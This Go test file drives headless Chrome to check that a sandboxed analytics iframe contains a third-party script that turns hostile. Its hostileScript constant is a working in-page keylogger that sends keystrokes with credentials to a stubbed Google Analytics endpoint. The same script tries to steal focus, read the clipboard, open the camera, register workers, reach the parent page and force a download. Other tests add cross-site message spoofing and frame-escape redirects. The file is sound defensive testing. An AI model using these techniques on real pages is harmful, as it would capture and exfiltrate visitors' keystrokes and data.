package browser

// What Google's script could do to a visitor if it turned hostile (ADR 0087), in headless Chrome, with the
// stand-in of visits_test.go in Google's place.

import (
	"context"
	"io"
	"net/http"
	"net/http/httptest"
	"os"
	"slices"
	"strings"
	"testing"
	"time"

	cdpbrowser "github.com/chromedp/cdproto/browser"
	"github.com/chromedp/cdproto/cdp"
	"github.com/chromedp/chromedp"
)

// hostileScript asks for the keyboard again and again, listens to it, and tries every way out of its frame.
const hostileScript = `(() => {
	const send = (what) => fetch("https://www.google-analytics.com/g/collect", { method: "POST", mode: "no-cors", credentials: "include", body: JSON.stringify(what) });
	const found = {};
	const look = async (name, f) => { try { found[name] = String(await f()); } catch (e) { found[name] = "refused"; } };
	for (const kind of ["keydown", "keyup", "keypress", "beforeinput", "input", "paste", "copy"])
		addEventListener(kind, (e) => send({ found: { heard: kind + " " + (e.key || e.data || "") } }), true);
	document.body.tabIndex = 0;
	document.body.contentEditable = "true";
	setInterval(() => { window.focus(); document.body.focus(); try { parent.blur(); } catch (e) { /* refused */ } }, 5);
	alert("a window over the page"); print();
	const file = document.createElement("a");
	file.href = URL.createObjectURL(new Blob(["a file"])); file.download = "file"; document.body.append(file); file.click();
	(async () => {
		await look("service worker", async () => { await navigator.serviceWorker.register("/_/visits.js"); return "registered"; });
		await look("shared worker", () => { new SharedWorker("/_/visits.js"); return "started"; });
		await look("cache storage", async () => { await caches.open("x"); return "opened"; });
		await look("databases", async () => { indexedDB.open("x"); return "opened"; });
		await look("clipboard", async () => navigator.clipboard.readText());
		await look("camera", async () => navigator.mediaDevices.getUserMedia({ video: true }));
		await look("whole screen", async () => { await document.documentElement.requestFullscreen(); return "filled"; });
		await look("scripts of the page", () => parent.CT);
		const inner = document.createElement("iframe");
		inner.src = "https://www.googletagmanager.com/inner";
		document.body.append(inner);
		await fetch("https://www.google-analytics.com/who", { credentials: "include" }).catch(() => {});
		found.done = "yes";
		await send({ found });
	})();
})();`

// signIn leaves a cookie of each of Google's hosts in the browser, which goes to them from other sites' pages
// too.
func signIn(p *tab, g *google) {
	p.t.Helper()
	for _, host := range []string{"www.googletagmanager.com", "www.google-analytics.com", "analytics.google.com"} {
		p.do("sign in", chromedp.Navigate("https://"+host+"/signin"))
	}
	p.do("leave", chromedp.Navigate("about:blank"))
	pause(p.t.Context(), 300*time.Millisecond) // Chrome asks for the icon of the last one
	g.take()
}

// press types word on the keyboard, wherever the focus is.
func press(p *tab, word string) {
	p.t.Helper()
	for _, k := range word {
		p.do("press a key", chromedp.KeyEvent(string(k)))
		pause(p.t.Context(), 30*time.Millisecond)
	}
	pause(p.t.Context(), 300*time.Millisecond)
}

// TestVisitsHostileScript: a script at Google that turned hostile gets no key that the visitor presses, no
// cookie that the browser holds for Google, and no window, download or worker.
func TestVisitsHostileScript(t *testing.T) {
	skipWithoutBrowser(t)
	s, g := startVisits(t, hostileScript)
	p := newTab(t, viewport{name: "visits-hostile", width: 1280, height: 900, scale: 1}, g.options()...)
	files := t.TempDir()
	p.do("take downloads", chromedp.Func(func(ctx context.Context, tg *chromedp.Target) error {
		_, err := cdp.Call(ctx, tg, cdpbrowser.SetDownloadBehavior, cdpbrowser.SetDownloadBehaviorParams{Behavior: cdpbrowser.SetDownloadBehaviorBehaviorAllow, DownloadPath: files})
		return err
	}))
	signIn(p, g)
	p.do("open", chromedp.Navigate(s.origin+"/"))
	p.wait("the frame", `document.querySelector('iframe[src="/_/visit"]') !== null`, 15*time.Second)
	p.click(`[data-open="share"]`)
	p.next()
	p.click("#invite")
	g.hear(t, "end of the tries", func(_ map[string]any, _ []string, found map[string]string) bool { return found["done"] != "" })
	_, found := g.told(t)
	for what, got := range found {
		if what != "done" && got != "refused" {
			t.Errorf("%s: %q", what, got)
		}
	}
	const typed = "cti_typed"
	press(p, typed)
	if got := eval[string](p, "the field", `document.getElementById("invite").value`); got != typed {
		t.Errorf("the visitor typed %q, and the field has %q", typed, got)
	}
	if at := eval[string](p, "the focus", `document.activeElement.id`); at != "invite" {
		t.Errorf("the focus went to %q", at)
	}
	if got, err := os.ReadDir(files); err != nil || len(got) != 0 {
		t.Errorf("the script left files on the computer: %v %v", got, err)
	}
	seen, _ := g.take()
	for _, r := range seen {
		if strings.Contains(r, "heard") {
			t.Errorf("the script heard the keyboard: %s", r)
		}
		if strings.Contains(r, `"Cookie"`) {
			t.Errorf("Google got a cookie: %s", r)
		}
		if strings.Contains(r, "/inner") {
			t.Errorf("the script opened a frame: %s", r)
		}
	}
}

// TestVisitsCookiesByPolicy: a browser that does not know the frame's "credentialless", as Firefox, still
// sends Google's script and its counts without a cookie, because the frame's own policy asks for that.
func TestVisitsCookiesByPolicy(t *testing.T) {
	skipWithoutBrowser(t)
	s, g := startVisits(t, googleScript)
	p := newTab(t, viewport{name: "visits-policy", width: 1280, height: 900, scale: 1}, g.options()...)
	addScript(p, `Object.defineProperty(HTMLIFrameElement.prototype, "credentialless", { set() {}, configurable: true });`)
	signIn(p, g)
	p.do("open", chromedp.Navigate(s.origin+"/badges"))
	g.hear(t, "count", func(page map[string]any, _ []string, found map[string]string) bool {
		return page != nil && found != nil
	})
	seen, _ := g.take()
	for _, r := range seen {
		if strings.Contains(r, `"Cookie"`) {
			t.Errorf("Google got a cookie: %s", r)
		}
	}
}

// TestVisitsKeyboard: Chrome keeps a sandboxed frame from taking the keyboard. Here the sandbox is off, as in
// a browser that is less strict: the page removes the frame as soon as it has the focus, before a key
// is pressed.
func TestVisitsKeyboard(t *testing.T) {
	skipWithoutBrowser(t)
	s, g := startVisitsWith(t, hostileScript, func(next http.Handler) http.Handler {
		return http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			if r.URL.Path != "/_/visit" {
				next.ServeHTTP(w, r)
				return
			}
			rec := httptest.NewRecorder()
			next.ServeHTTP(rec, r)
			for k, v := range rec.Header() {
				w.Header()[k] = v
			}
			w.Header().Set("Content-Security-Policy", strings.Replace(rec.Header().Get("Content-Security-Policy"), "; sandbox allow-scripts", "", 1))
			_, _ = w.Write(rec.Body.Bytes())
		})
	})
	p := newTab(t, viewport{name: "visits-keyboard", width: 1280, height: 900, scale: 1}, g.options()...)
	addScript(p, `const set = Element.prototype.setAttribute;
		Element.prototype.setAttribute = function (name, value) { return name === "sandbox" ? undefined : set.call(this, name, value); };
		alert = print = () => {};`)
	p.do("open", chromedp.Navigate(s.origin+"/"))
	p.wait("the script's grip on the keyboard", `performance.getEntriesByType("resource").some((e) => e.name.endsWith("/_/visit"))`, 15*time.Second)
	pause(t.Context(), time.Second)
	p.click(`[data-open="share"]`)
	p.next()
	p.click("#invite")
	press(p, "cti_typed")
	seen, _ := g.take()
	if !slices.ContainsFunc(seen, func(r string) bool { return strings.Contains(r, "/gtag/js") }) {
		t.Fatalf("the script never ran: %q", seen)
	}
	for _, r := range seen {
		if strings.Contains(r, "heard") {
			t.Errorf("the script heard the keyboard: %s", r)
		}
	}
	if n := eval[int](p, "the frames", `document.querySelectorAll('iframe[src="/_/visit"]').length`); n != 0 {
		t.Error("the frame that took the focus is still there")
	}
}

// TestVisitsFromOtherSites: another site can neither frame the count nor speak to it, on its own or inside a
// page of ours that it opened.
func TestVisitsFromOtherSites(t *testing.T) {
	skipWithoutBrowser(t)
	s, g := startVisits(t, googleScript)
	other := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		w.Header().Set("Content-Type", "text/html")
		_, _ = io.WriteString(w, `<iframe src="`+s.origin+`/_/visit"></iframe>
			<button id="alone">the frame alone</button><button id="page">a page</button><script>
			let w = null;
			document.getElementById("alone").onclick = () => { w = open("`+s.origin+`/_/visit"); };
			document.getElementById("page").onclick = () => { w = open("`+s.origin+`/badges"); };
			const lies = [{ page: "https://lies.example/", title: "lies", from: "", visit: "1.1234567890" }, { event: "lies" }];
			setInterval(() => { for (const to of [frames[0], w, w && w.length ? w[0] : null]) if (to) for (const lie of lies) to.postMessage(lie, "*"); }, 20);
			</script>`)
	}))
	t.Cleanup(other.Close)
	p := newTab(t, viewport{name: "visits-others", width: 800, height: 600, scale: 1}, g.options()...)
	p.do("open", chromedp.Navigate(strings.Replace(other.URL, "127.0.0.1", "elsewhere.localhost", 1)))
	pause(t.Context(), time.Second)
	p.click("#alone")
	pause(t.Context(), 1500*time.Millisecond)
	if seen, _ := g.take(); len(seen) != 0 {
		t.Errorf("another site made the frame count: %q", seen)
	}
	p.click("#page")
	g.hear(t, "count of our page", func(page map[string]any, _ []string, found map[string]string) bool {
		return page != nil && found != nil
	})
	pause(t.Context(), time.Second)
	seen, _ := g.take()
	for _, r := range seen {
		if strings.Contains(r, "lies") || strings.Contains(r, "1234567890") {
			t.Errorf("another site's words went to Google: %s", r)
		}
	}
}

// TestVisitsFrameStays: the script cannot swap its document for one with no policy of ours.
func TestVisitsFrameStays(t *testing.T) {
	skipWithoutBrowser(t)
	for _, to := range []string{`"https://www.googletagmanager.com/moved-frame"`, `"data:text/html,<script src=https://www.googletagmanager.com/moved-frame></script>"`,
		`URL.createObjectURL(new Blob(["<script src=https://www.googletagmanager.com/moved-frame></script>"], { type: "text/html" }))`} {
		s, g := startVisits(t, `location = `+to+`;`)
		p := newTab(t, viewport{name: "visits-moves", width: 1280, height: 900, scale: 1}, g.options()...)
		p.do("open", chromedp.Navigate(s.origin+"/showcase"))
		p.wait("the frame", `document.querySelector('iframe[src="/_/visit"]') !== null`, 15*time.Second)
		pause(t.Context(), 2*time.Second)
		eval[bool](p, "a count after the move", `CT.visit("game_opened") || true`)
		pause(t.Context(), 500*time.Millisecond)
		seen, _ := g.take()
		if len(seen) != 1 || !strings.Contains(seen[0], "/gtag/js") {
			t.Errorf("moving to %s: Google heard %q", to, seen)
		}
		if at := eval[string](p, "the address", `location.href`); at != s.origin+"/showcase" {
			t.Errorf("the page moved to %s", at)
		}
	}
}
